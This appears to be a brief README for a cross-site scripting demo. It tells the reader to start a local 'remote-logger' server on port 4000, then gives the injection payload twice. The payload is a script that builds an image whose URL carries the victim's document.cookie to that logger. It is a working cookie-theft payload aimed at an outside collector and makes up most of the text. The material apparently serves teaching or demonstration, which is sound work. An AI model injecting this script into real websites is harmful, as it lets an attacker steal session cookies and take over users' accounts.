This demo targets the `remote-logger` app directly on `http://localhost:4000`
instead of going through an ngrok tunnel. Start `remote-logger` (`npm start`
in that folder, listens on port 4000) alongside this app before injecting the
payload below.

### To inject the image that extracts the cookie

<script>var img = new Image();img.src="http://localhost:4000/hamster.jpg?cookie="+encodeURIComponent(document.cookie);document.body.appendChild(img);</script>

<script>
    var img = new Image();
    img.src="http://localhost:4000/hamster.jpg?cookie="+encodeURIComponent(document.cookie);
    document.body.appendChild(img);
</script>
